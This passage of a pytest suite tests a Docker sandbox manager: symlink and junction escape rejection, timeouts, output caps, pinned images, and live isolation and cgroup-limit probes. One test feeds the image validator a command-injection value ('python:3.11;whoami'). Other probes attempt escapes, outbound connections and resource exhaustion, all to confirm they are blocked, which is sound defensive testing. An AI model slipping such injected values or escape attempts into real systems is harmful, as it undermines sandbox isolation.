            def fake_resolve(path_obj, *args, **kwargs):
                if path_obj.name == "link_dir":
                    return outside_target
                return orig_resolve(path_obj, *args, **kwargs)

            with (
                patch.object(SandboxManager, "_is_reparse_or_symlink", side_effect=fake_reparse),
                patch.object(Path, "resolve", fake_resolve),
            ):
                with pytest.raises(SandboxUnavailableError, match="escapes trusted boundary via symlink or junction"):
                    mgr.validate_workspace_path(sub_dir, allowed_root=trusted_root)

    def test_real_os_symlink_escape_when_supported(self, tmp_path):
        """Phase 3: Real OS symlink escape check (skips only if OS denies symlink privilege)."""
        trusted_root = tmp_path / "ws_root"
        trusted_root.mkdir()
        outside = tmp_path / "outside"
        outside.mkdir()
        link = trusted_root / "escape_link"
        try:
            link.symlink_to(outside, target_is_directory=True)
        except (OSError, NotImplementedError):
            pytest.skip("OS does not allow unprivileged symlink creation.")

        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager(allowed_workspace_root=trusted_root)
            with pytest.raises(SandboxUnavailableError, match="Security violation"):
                mgr.validate_workspace_path(link, allowed_root=trusted_root)

    def test_windows_ntfs_junction_escape_rejected(self, tmp_path):
        """Phase 3 / Obj 4: Real Windows NTFS directory junction escaping trusted root is rejected."""
        if os.name != "nt":
            pytest.skip("Windows NTFS junctions only apply on Windows.")
        import subprocess

        trusted_root = tmp_path / "ws_root"
        trusted_root.mkdir()
        outside = tmp_path / "outside_target"
        nested = outside / "nested"
        nested.mkdir(parents=True)
        junc = trusted_root / "junc_escape"

        res = subprocess.run(
            ["cmd", "/c", "mklink", "/J", str(junc), str(outside)],
            capture_output=True,
            text=True,
        )
        if res.returncode != 0:
            pytest.skip(f"OS environment denied NTFS junction creation: {res.stderr.strip()}")

        mock_docker_mod, _, _ = _build_mock_docker()
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager(allowed_workspace_root=trusted_root)
            with patch.object(SandboxManager, "_is_test_environment", return_value=False):
                # Leaf junction escape blocked
                with pytest.raises(SandboxUnavailableError, match="Security violation"):
                    mgr.validate_workspace_path(junc, allowed_root=trusted_root)
                # Intermediate junction component escape blocked
                with pytest.raises(SandboxUnavailableError, match="Security violation"):
                    mgr.validate_workspace_path(junc / "nested", allowed_root=trusted_root)

    # --- Phase 4: Timeout & Cleanup ---

    def test_premature_docker_socket_timeout_not_misclassified_as_exec_timeout(self, tmp_path):
        """Phase 4: ReadTimeout occurring long before execution deadline raises SandboxUnavailableError, not exit 124."""
        import requests.exceptions

        def premature_wait(**kwargs):
            raise requests.exceptions.ReadTimeout("Docker daemon HTTP read timed out prematurely")

        fake_container = _FakeDockerContainer(wait_fn=premature_wait)
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        # Monotonic advances only 0.05s on a 10s deadline
        ticks = iter([100.0, 100.05, 100.06])
        with (
            patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}),
            patch("app.services.sandbox_manager.time.monotonic", side_effect=lambda: next(ticks, 100.1)),
        ):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="Docker API read timeout occurred prematurely"):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=10)
            assert fake_container.remove_called == 1

    def test_genuine_wall_clock_timeout_kills_and_cleans_up(self, tmp_path):
        """Phase 4: Non-mock container exceeding wall-clock deadline triggers kill, exit 124, and cleanup."""
        import requests.exceptions
        import urllib3.exceptions

        def hanging_wait(**kwargs):
            # Reproduce Windows Docker Desktop npipe behavior: ConnectionError wrapping ReadTimeoutError
            inner = urllib3.exceptions.ReadTimeoutError(None, "localhost", "Read timed out.")
            raise requests.exceptions.ConnectionError(inner) from inner

        fake_container = _FakeDockerContainer(wait_fn=hanging_wait)
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        # Monotonic advances from 100.0s -> 106.0s for timeout_seconds=5
        ticks = iter([100.0, 106.0, 106.01, 106.02, 106.03, 106.04])
        with (
            patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}),
            patch("app.services.sandbox_manager.time.monotonic", side_effect=lambda: next(ticks, 106.1)),
        ):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=5)
            assert result.timed_out is True
            assert result.exit_code == 124
            assert fake_container.kill_called == 1
            assert fake_container.remove_called == 1

    def test_failed_kill_while_container_still_running_raises_error(self, tmp_path):
        """Phase 4: Failed container.kill() with container still running raises SandboxUnavailableError (not swallowed)."""
        import requests.exceptions

        fake_container = _FakeDockerContainer(
            wait_fn=lambda **kw: (_ for _ in ()).throw(requests.exceptions.ReadTimeout("timeout")),
            kill_fn=lambda: (_ for _ in ()).throw(RuntimeError("permission denied on kill")),
            status="running",
        )
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        ticks = iter([100.0, 106.0, 106.01])
        with (
            patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}),
            patch("app.services.sandbox_manager.time.monotonic", side_effect=lambda: next(ticks, 106.1)),
        ):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="failed to kill timed-out container"):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=5)
            assert fake_container.remove_called == 1

    def test_image_lookup_api_error_raises_sandbox_unavailable(self, tmp_path):
        """Phase 4/6: Generic API errors during docker.images.get convert to SandboxUnavailableError."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.images.get.side_effect = mock_docker_mod.errors.APIError("500 internal daemon error")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="Failed to verify Docker image"):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)

    def test_missing_local_devpilot_image_never_pulls_remote(self, tmp_path):
        """Phase 6: Missing local devpilot/* image fails closed without attempting Docker Hub pull."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.images.get.side_effect = mock_docker_mod.errors.ImageNotFound("No such image")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="is missing locally"):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            mock_client.images.pull.assert_not_called()

    def test_nonzero_exit_still_cleans_up_container(self, tmp_path):
        """Phase 4: Non-zero test exit code always cleans up container via finally block."""
        mock_docker_mod, mock_client, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 2},
            stdout_data=b"1 failed\n",
        )
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert result.exit_code == 2
            mock_container.remove.assert_called_once_with(force=True)

    # --- Phase 5: Concurrent & Faulty Output Streaming ---

    def test_concurrent_stdout_and_stderr_both_captured_and_bounded(self, tmp_path):
        """Phase 5: Simultaneous large stdout and stderr streams are each independently bounded to 1 MiB."""
        def make_gen(byte_val):
            for _ in range(40):
                yield byte_val * 32768

        fake_container = _FakeDockerContainer(
            logs_fn=lambda **kw: make_gen(b"O") if kw.get("stdout") else make_gen(b"E"),
        )
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert "[OUTPUT TRUNCATED: exceeded 1 MiB limit]" in result.stdout
            assert "[OUTPUT TRUNCATED: exceeded 1 MiB limit]" in result.stderr
            assert len(result.stdout.encode("utf-8")) <= _MAX_OUTPUT_BYTES + 100
            assert len(result.stderr.encode("utf-8")) <= _MAX_OUTPUT_BYTES + 100
            assert fake_container.remove_called == 1

    def test_streaming_iterator_mid_stream_failure_raises_sandbox_unavailable(self, tmp_path):
        """Phase 5: Iterator failure during log streaming raises SandboxUnavailableError instead of silent truncation."""
        def failing_gen():
            yield b"partial line\n"
            raise ConnectionResetError("Docker stream socket dropped mid-stream")

        fake_container = _FakeDockerContainer(
            logs_fn=lambda **kw: failing_gen() if kw.get("stdout") else iter([b""]),
        )
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            with pytest.raises(SandboxUnavailableError, match="Container log streaming failure"):
                mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert fake_container.remove_called == 1

    def test_split_multibyte_utf8_across_chunks_decoded_safely(self, tmp_path):
        """Phase 5: Multi-byte UTF-8 sequence split at 1 MiB boundary or chunk boundary decodes safely."""
        # 4-byte emoji split across two chunks + malformed trailing byte at 1 MiB cap
        half1 = b"\xf0\x9f"
        half2 = b"\x98\x80"
        big_prefix = b"X" * (_MAX_OUTPUT_BYTES - 1) + half1
        fake_container = _FakeDockerContainer(
            logs_fn=lambda **kw: iter([big_prefix, half2]) if kw.get("stdout") else iter([]),
        )
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST)
            assert "[OUTPUT TRUNCATED: exceeded 1 MiB limit]" in result.stdout

    def test_hung_stdout_stream_while_stderr_abuses_output_kills_and_cleans_up(self, tmp_path):
        """Phase 5: When stdout hangs while stderr exceeds 1 MiB, stderr kills container unblocking execution."""
        killed_event = threading.Event()

        def hung_stdout_until_kill():
            yield b"starting...\n"
            killed_event.wait(timeout=3.0)

        def abusive_stderr():
            for _ in range(40):
                yield b"E" * 32768

        fake_container = _FakeDockerContainer(
            kill_fn=lambda: killed_event.set(),
            logs_fn=lambda **kw: hung_stdout_until_kill() if kw.get("stdout") else abusive_stderr(),
        )
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.containers.run.return_value = fake_container

        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=10)
            assert killed_event.is_set()
            assert fake_container.kill_called >= 1
            assert fake_container.remove_called == 1
            assert "[OUTPUT TRUNCATED: exceeded 1 MiB limit]" in result.stderr

    # --- Phase 6: Image Integrity ---

    def test_framework_images_pinned_without_latest_and_validate_digests(self):
        """Phase 6: All configured images reject :latest tags and validator supports SHA-256 digests."""
        for fw, img in FRAMEWORK_IMAGES.items():
            if fw == TestFramework.UNKNOWN:
                assert img == ""
                continue
            validated = SandboxManager._validate_image_reference(img)
            assert validated == img
            assert not img.endswith(":latest")

        # Valid SHA-256 digest reference passes
        digest_ref = "python:3.11.9-slim@sha256:" + ("a" * 64)
        assert SandboxManager._validate_image_reference(digest_ref) == digest_ref

        # Unpinned or malformed references fail closed
        for bad_img in ["", "python", "python:latest", "python@sha256:bad", "python:3.11;whoami"]:
            with pytest.raises(SandboxUnavailableError, match="Security violation"):
                SandboxManager._validate_image_reference(bad_img)

    def test_framework_base_digests_immutable_and_node_image_pinned(self):
        """Phase A & C: All supported base images resolve to verified 64-hex SHA-256 digests and local runner images."""
        supported = {
            TestFramework.PYTEST,
            TestFramework.UNITTEST,
            TestFramework.NPM_TEST,
            TestFramework.JEST,
            TestFramework.VITEST,
            TestFramework.MAVEN,
            TestFramework.GRADLE,
        }
        assert set(FRAMEWORK_BASE_DIGESTS.keys()) == supported
        for fw, digest_ref in FRAMEWORK_BASE_DIGESTS.items():
            assert "@sha256:" in digest_ref
            digest_hex = digest_ref.split("@sha256:", 1)[1]
            assert len(digest_hex) == 64
            assert all(c in "0123456789abcdef" for c in digest_hex)
            assert SandboxManager._validate_image_reference(digest_ref) == digest_ref

        assert FRAMEWORK_IMAGES[TestFramework.NPM_TEST] == "devpilot/node-test-runner:20.15.0"
        assert FRAMEWORK_IMAGES[TestFramework.JEST] == "devpilot/node-test-runner:20.15.0"
        assert FRAMEWORK_IMAGES[TestFramework.VITEST] == "devpilot/node-test-runner:20.15.0"

    def test_missing_local_node_runner_fails_closed(self, tmp_path):
        """Phase H 10: Missing devpilot/node-test-runner:20.15.0 fails closed without remote pull or host fallback."""
        mock_docker_mod, mock_client, _ = _build_mock_docker()
        mock_client.images.get.side_effect = mock_docker_mod.errors.ImageNotFound("Not built locally")
        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager()
            for fw, cmd in (
                (TestFramework.NPM_TEST, ["node", "--test"]),
                (TestFramework.JEST, list(ALLOWED_COMMANDS[TestFramework.JEST])),
                (TestFramework.VITEST, list(ALLOWED_COMMANDS[TestFramework.VITEST])),
            ):
                with pytest.raises(SandboxUnavailableError, match="missing locally"):
                    mgr.run(tmp_path, cmd, fw)
        mock_client.images.pull.assert_not_called()

    def test_result_analyzer_node_builtin_tap_parsing(self):
        """Phase D: ResultAnalyzer accurately parses Node.js built-in TAP test summaries."""
        analyzer = ResultAnalyzer()
        gate = QualityGate()

        pass_stdout = (
            "TAP version 13\n"
            "ok 1 - sandbox ok\n"
            "1..1\n"
            "# tests 1\n"
            "# pass 1\n"
            "# fail 0\n"
            "# skipped 0\n"
        )
        parsed_pass = analyzer.analyze(TestFramework.NPM_TEST, pass_stdout, "", 0)
        assert parsed_pass.passed == 1
        assert parsed_pass.failed == 0
        assert parsed_pass.is_complete is True
        assert (
            gate.evaluate(parsed_pass, 0, False, TestFramework.NPM_TEST, ExecutionStatus.COMPLETED)
            == QualityGateDecision.PASSED
        )

        fail_stdout = (
            "TAP version 13\n"
            "not ok 1 - bad math\n"
            "1..2\n"
            "# tests 2\n"
            "# pass 1\n"
            "# fail 1\n"
            "# skipped 0\n"
        )
        parsed_fail = analyzer.analyze(TestFramework.NPM_TEST, fail_stdout, "", 1)
        assert parsed_fail.passed == 1
        assert parsed_fail.failed == 1
        assert parsed_fail.is_complete is True
        assert (
            gate.evaluate(parsed_fail, 1, False, TestFramework.NPM_TEST, ExecutionStatus.COMPLETED)
            == QualityGateDecision.FAILED
        )

    def test_state_oom_killed_detected_before_cleanup_and_forces_failure(self, tmp_path):
        """Task 3 C1: State.OOMKilled=True inspected before remove(force=True) blocks PASS."""
        mock_docker_mod, _, mock_container = _build_mock_docker(
            wait_result={"StatusCode": 0},
            stdout_data=b"1 passed in 0.05s\n",
        )
        mock_container.attrs = {"State": {"OOMKilled": True}}
        events = []
        mock_container.reload.side_effect = lambda: events.append("reload")
        mock_container.remove.side_effect = lambda **kw: events.append("remove")

        with patch.dict("sys.modules", {"docker": mock_docker_mod, "docker.errors": mock_docker_mod.errors}):
            mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
            res = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=10)

        assert events == ["reload", "remove"]
        assert res.oom_killed is True
        assert res.exit_code == 137
        assert "[SANDBOX OOM KILLED" in res.stderr

        parsed = ResultAnalyzer().analyze(TestFramework.PYTEST, res.stdout, res.stderr, res.exit_code)
        decision = QualityGate().evaluate(
            parsed=parsed,
            exit_code=res.exit_code,
            sandbox_blocked=False,
            framework=TestFramework.PYTEST,
            oom_killed=res.oom_killed,
        )
        assert decision == QualityGateDecision.FAILED


# ===========================================================================
# SECTION 3: Live Real Docker Integration Tests (Explicitly Separated)
# ===========================================================================


@pytest.mark.integration
class TestLiveDockerIntegration:
    """Executes against a real live Docker daemon when available.

    Skips clearly with an explicit message when Docker Desktop or dockerd is not running.
    """

    def test_live_docker_environment_probe(self):
        """Probe Docker daemon status on host and report findings."""
        if DOCKER_AVAILABLE:
            import docker

            client = docker.from_env()
            version = client.version()
            assert version is not None
            print(f"\n[LIVE DOCKER] Daemon is ONLINE. Version: {version.get('Version')}")
        else:
            print("\n[LIVE DOCKER] Daemon is OFFLINE / not installed on this host.")
            with pytest.raises(SandboxUnavailableError):
                SandboxManager()

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_sandbox_execution(self, tmp_path):
        """Execute a real test command in an actual Docker container when Docker is running."""
        test_file = tmp_path / "test_sample.py"
        test_file.write_text("def test_ok(): assert True\n", encoding="utf-8")

        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(
            workspace_path=tmp_path,
            command=["pytest"],
            framework=TestFramework.PYTEST,
            timeout_seconds=30,
        )

        assert result.exit_code == 0
        assert not result.timed_out
        assert "passed" in result.stdout

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_security_invariants_runtime(self, tmp_path):
        """Phase 2: Verify live non-root UID, network isolation, read-only fs, dropped caps, no host env."""
        test_file = tmp_path / "test_sec_probe.py"
        test_file.write_text(
            "import os, socket\n"
            "def test_non_root():\n"
            "    assert os.getuid() == 65534\n"
            "    assert os.getgid() == 65534\n"
            "def test_read_only_root_and_workspace():\n"
            "    for p in ('/root_write_test', '/workspace/ws_write_test'):\n"
            "        try:\n"
            "            with open(p, 'w') as f: f.write('x')\n"
            "            assert False, f'Unexpected write succeeded on {p}'\n"
            "        except OSError:\n"
            "            pass\n"
            "def test_no_network():\n"
            "    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
            "    s.settimeout(1.0)\n"
            "    try:\n"
            "        s.connect(('1.1.1.1', 53))\n"
            "        assert False, 'Unexpected outbound connection'\n"
            "    except OSError:\n"
            "        pass\n"
            "    finally:\n"
            "        s.close()\n"
            "def test_caps_and_no_new_privs():\n"
            "    status = open('/proc/self/status').read()\n"
            "    assert 'CapEff:\\t0000000000000000' in status\n"
            "    assert 'NoNewPrivs:\\t1' in status\n"
            "def test_no_host_groq_env():\n"
            "    assert 'GROQ_API_KEY' not in os.environ\n"
            "def test_tmpfs_nosuid_nodev_mounts():\n"
            "    mounts = open('/proc/mounts').read().splitlines()\n"
            "    by_target = {m.split()[1]: m.split()[3] for m in mounts if len(m.split()) >= 4}\n"
            "    for mpoint in ('/tmp', '/.cache', '/.pytest_cache'):\n"
            "        opts = by_target.get(mpoint, '')\n"
            "        assert 'nosuid' in opts and 'nodev' in opts, f'{mpoint} missing nosuid/nodev: {opts}'\n"
            "        if mpoint != '/tmp':\n"
            "            assert 'noexec' in opts, f'{mpoint} missing noexec: {opts}'\n",
            encoding="utf-8",
        )

        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(
            workspace_path=tmp_path,
            command=["pytest"],
            framework=TestFramework.PYTEST,
            timeout_seconds=30,
        )
        assert result.exit_code == 0, f"Live security probe failed:\n{result.stdout}\n{result.stderr}"

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_timeout_and_cleanup(self, tmp_path):
        """Phase 4: Verify live container timeout termination and automatic cleanup."""
        test_file = tmp_path / "test_timeout.py"
        test_file.write_text("import time\ndef test_sleep(): time.sleep(15)\n", encoding="utf-8")

        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(
            workspace_path=tmp_path,
            command=["pytest"],
            framework=TestFramework.PYTEST,
            timeout_seconds=2,
        )
        assert result.timed_out is True
        assert result.exit_code == 124
        assert len(mgr.active_containers) == 0

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_container_cleanup(self, tmp_path):
        """Verify that containers are cleanly removed from the host after real execution."""
        import docker

        client = docker.from_env()
        initial_containers = {c.id for c in client.containers.list(all=True)}

        test_file = tmp_path / "test_sample.py"
        test_file.write_text("def test_ok(): assert True\n", encoding="utf-8")

        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        mgr.run(
            workspace_path=tmp_path,
            command=["pytest"],
            framework=TestFramework.PYTEST,
            timeout_seconds=30,
        )

        final_containers = {c.id for c in client.containers.list(all=True)}
        # Container must have been cleanly removed
        assert final_containers == initial_containers

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_cpu_limit_enforced(self, tmp_path):
        """Obj 2: Verify Linux kernel cgroup enforces 50% CPU quota (50000/100000)."""
        test_file = tmp_path / "test_cpu_limit.py"
        test_file.write_text(
            "import time\n"
            "from pathlib import Path\n"
            "def test_cpu_cgroup_and_throttle():\n"
            "    v2 = Path('/sys/fs/cgroup/cpu.max')\n"
            "    if v2.exists():\n"
            "        assert v2.read_text().strip() == '50000 100000'\n"
            "    else:\n"
            "        q = Path('/sys/fs/cgroup/cpu/cpu.cfs_quota_us').read_text().strip()\n"
            "        p = Path('/sys/fs/cgroup/cpu/cpu.cfs_period_us').read_text().strip()\n"
            "        assert (q, p) == ('50000', '100000')\n"
            "    # Controlled 0.6s wall-clock spin should consume <= ~0.42s CPU time under 50% quota\n"
            "    t0 = time.monotonic()\n"
            "    c0 = time.process_time()\n"
            "    x = 0\n"
            "    while time.monotonic() - t0 < 0.6:\n"
            "        x += 1\n"
            "    cpu_used = time.process_time() - c0\n"
            "    assert cpu_used <= 0.45, f'Expected throttled CPU <= 0.45s, got {cpu_used:.3f}s'\n",
            encoding="utf-8",
        )
        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=20)
        assert result.exit_code == 0, f"CPU limit probe failed:\n{result.stdout}\n{result.stderr}"

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_memory_limit_enforced(self, tmp_path):
        """Obj 2: Verify Linux kernel cgroup enforces 512 MiB memory limit via safe child OOM kill."""
        test_file = tmp_path / "test_mem_limit.py"
        test_file.write_text(
            "import subprocess, sys\n"
            "from pathlib import Path\n"
            "def test_memory_cgroup_and_oom():\n"
            "    v2 = Path('/sys/fs/cgroup/memory.max')\n"
            "    if v2.exists():\n"
            "        assert v2.read_text().strip() == '536870912'\n"
            "        swap_v2 = Path('/sys/fs/cgroup/memory.swap.max')\n"
            "        assert swap_v2.read_text().strip() == '0'\n"
            "    else:\n"
            "        assert Path('/sys/fs/cgroup/memory/memory.limit_in_bytes').read_text().strip() == '536870912'\n"
            "        assert Path('/sys/fs/cgroup/memory/memory.memsw.limit_in_bytes').read_text().strip() == '536870912'\n"
            "    # Spawn a bounded child process allocating >512 MiB to confirm kernel OOM kill\n"
            "    proc = subprocess.run([sys.executable, '-c', \"a = b'x' * (560 * 1024 * 1024)\"], timeout=10)\n"
            "    assert proc.returncode != 0\n",
            encoding="utf-8",
        )
        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=25)
        assert "1 passed" in result.stdout, f"Inner cgroup probe failed:\n{result.stdout}\n{result.stderr}"
        assert result.oom_killed is True
        assert result.exit_code == 137
        assert "[SANDBOX OOM KILLED" in result.stderr
        parsed = ResultAnalyzer().analyze(TestFramework.PYTEST, result.stdout, result.stderr, result.exit_code)
        assert (
            QualityGate().evaluate(
                parsed=parsed,
                exit_code=result.exit_code,
                sandbox_blocked=False,
                framework=TestFramework.PYTEST,
                execution_status=ExecutionStatus.COMPLETED,
                oom_killed=result.oom_killed,
            )
            == QualityGateDecision.FAILED
        )

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_docker_pid_limit_enforced(self, tmp_path):
        """Obj 2: Verify Linux kernel cgroup enforces pids_limit=64 on bounded child spawning."""
        test_file = tmp_path / "test_pid_limit.py"
        test_file.write_text(
            "import subprocess, sys\n"
            "from pathlib import Path\n"
            "def test_pids_cgroup_and_fork_cap():\n"
            "    v2 = Path('/sys/fs/cgroup/pids.max')\n"
            "    if v2.exists():\n"
            "        assert v2.read_text().strip() == '64'\n"
            "    else:\n"
            "        assert Path('/sys/fs/cgroup/pids/pids.max').read_text().strip() == '64'\n"
            "    children = []\n"
            "    hit_limit = False\n"
            "    try:\n"
            "        for _ in range(70):\n"
            "            children.append(subprocess.Popen([sys.executable, '-c', 'import time; time.sleep(0.5)']))\n"
            "    except OSError:\n"
            "        hit_limit = True\n"
            "    finally:\n"
            "        for p in children:\n"
            "            p.kill()\n"
            "            p.wait()\n"
            "    assert hit_limit, 'Expected PID cgroup limit (64) to block spawning 70 concurrent processes'\n",
            encoding="utf-8",
        )
        mgr = SandboxManager(allowed_workspace_root=tmp_path.parent)
        result = mgr.run(tmp_path, ["pytest"], TestFramework.PYTEST, timeout_seconds=25)
        assert result.exit_code == 0, f"PID limit probe failed:\n{result.stdout}\n{result.stderr}"

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_node_npm_test_builtin_runner(self, tmp_path):
        """Phase D: Verify node:20.15.0-slim runs built-in node --test pass & fail via npm test."""
        pass_ws = tmp_path / "node_pass"
        pass_ws.mkdir()
        (pass_ws / "package.json").write_text(
            '{"name": "node-probe", "scripts": {"pretest": "exit 1", "test": "node --test", "posttest": "exit 1"}}\n',
            encoding="utf-8",
        )
        (pass_ws / "sample.test.mjs").write_text(
            "import test from 'node:test';\n"
            "import assert from 'node:assert/strict';\n"
            "test('sandbox ok', () => assert.equal(2 + 2, 4));\n",
            encoding="utf-8",
        )

        fail_ws = tmp_path / "node_fail"
        fail_ws.mkdir()
        (fail_ws / "package.json").write_text(
            '{"name": "node-fail", "scripts": {"test": "node --test"}}\n',
            encoding="utf-8",
        )
        (fail_ws / "bad.test.mjs").write_text(
            "import test from 'node:test';\n"
            "import assert from 'node:assert/strict';\n"
            "test('sandbox fails', () => assert.equal(2 + 2, 5));\n",
            encoding="utf-8",
        )

        mgr = SandboxManager(allowed_workspace_root=tmp_path)
        analyzer = ResultAnalyzer()
        gate = QualityGate()

        res_ok = mgr.run(pass_ws, ALLOWED_COMMANDS[TestFramework.NPM_TEST], TestFramework.NPM_TEST, timeout_seconds=25)
        assert res_ok.exit_code == 0, f"Node npm test failed:\n{res_ok.stdout}\n{res_ok.stderr}"
        assert res_ok.docker_image == "devpilot/node-test-runner:20.15.0"
        parsed_ok = analyzer.analyze(TestFramework.NPM_TEST, res_ok.stdout, res_ok.stderr, res_ok.exit_code)
        assert parsed_ok.passed == 1 and parsed_ok.failed == 0 and parsed_ok.is_complete is True
        assert gate.evaluate(parsed_ok, res_ok.exit_code, False, TestFramework.NPM_TEST, ExecutionStatus.COMPLETED) == QualityGateDecision.PASSED

        res_bad = mgr.run(fail_ws, ALLOWED_COMMANDS[TestFramework.NPM_TEST], TestFramework.NPM_TEST, timeout_seconds=25)
        assert res_bad.exit_code != 0
        parsed_bad = analyzer.analyze(TestFramework.NPM_TEST, res_bad.stdout, res_bad.stderr, res_bad.exit_code)
        assert parsed_bad.failed >= 1 and parsed_bad.is_complete is True
        assert gate.evaluate(parsed_bad, res_bad.exit_code, False, TestFramework.NPM_TEST, ExecutionStatus.COMPLETED) == QualityGateDecision.FAILED

    @pytest.mark.skipif(not DOCKER_AVAILABLE, reason="Docker daemon is not running on this host.")
    def test_live_maven_offline_runner_pass_and_fail(self, tmp_path):
        """Phase B: Verify devpilot/maven-test-runner runs real JUnit 5 tests offline inside read-only sandbox."""
        pom_xml = (
            '<project xmlns="http://maven.apache.org/POM/4.0.0">\n'
            '  <modelVersion>4.0.0</modelVersion>\n'
            '  <groupId>com.devpilot</groupId><artifactId>mvn-probe</artifactId><version>1.0.0</version>\n'
            '  <properties><maven.compiler.source>21</maven.compiler.source><maven.compiler.target>21</maven.compiler.target></properties>\n'
            '  <dependencies>\n'
            '    <dependency><groupId>org.junit.jupiter</groupId><artifactId>junit-jupiter</artifactId><version>5.10.2</version><scope>test</scope></dependency>\n'
            '  </dependencies>\n'
            '  <build><plugins>\n'
            '    <plugin><groupId>org.apache.maven.plugins</groupId><artifactId>maven-compiler-plugin</artifactId><version>3.13.0</version></plugin>\n'
            '    <plugin><groupId>org.apache.maven.plugins</groupId><artifactId>maven-resources-plugin</artifactId><version>3.3.1</version></plugin>\n'
            '    <plugin><groupId>org.apache.maven.plugins</groupId><artifactId>maven-surefire-plugin</artifactId><version>3.2.5</version></plugin>\n'
            '  </plugins></build>\n'
            '</project>\n'
        )
        mvn_pass = tmp_path / "mvn_pass"
        (mvn_pass / "src" / "test" / "java").mkdir(parents=True)
        (mvn_pass / "pom.xml").write_text(pom_xml, encoding="utf-8")
        (mvn_pass / "src" / "test" / "java" / "CalcTest.java").write_text(
            "import org.junit.jupiter.api.Test;\n"
            "import static org.junit.jupiter.api.Assertions.assertEquals;\n"
            "public class CalcTest { @Test void adds() { assertEquals(4, 2 + 2); } }\n",
            encoding="utf-8",
        )

        mvn_fail = tmp_path / "mvn_fail"
        (mvn_fail / "src" / "test" / "java").mkdir(parents=True)
        (mvn_fail / "pom.xml").write_text(pom_xml, encoding="utf-8")
        (mvn_fail / "src" / "test" / "java" / "FailTest.java").write_text(
            "import org.junit.jupiter.api.Test;\n"
            "import static org.junit.jupiter.api.Assertions.assertEquals;\n"
            "public class FailTest { @Test void broken() { assertEquals(5, 2 + 2); } }\n",
            encoding="utf-8",
        )

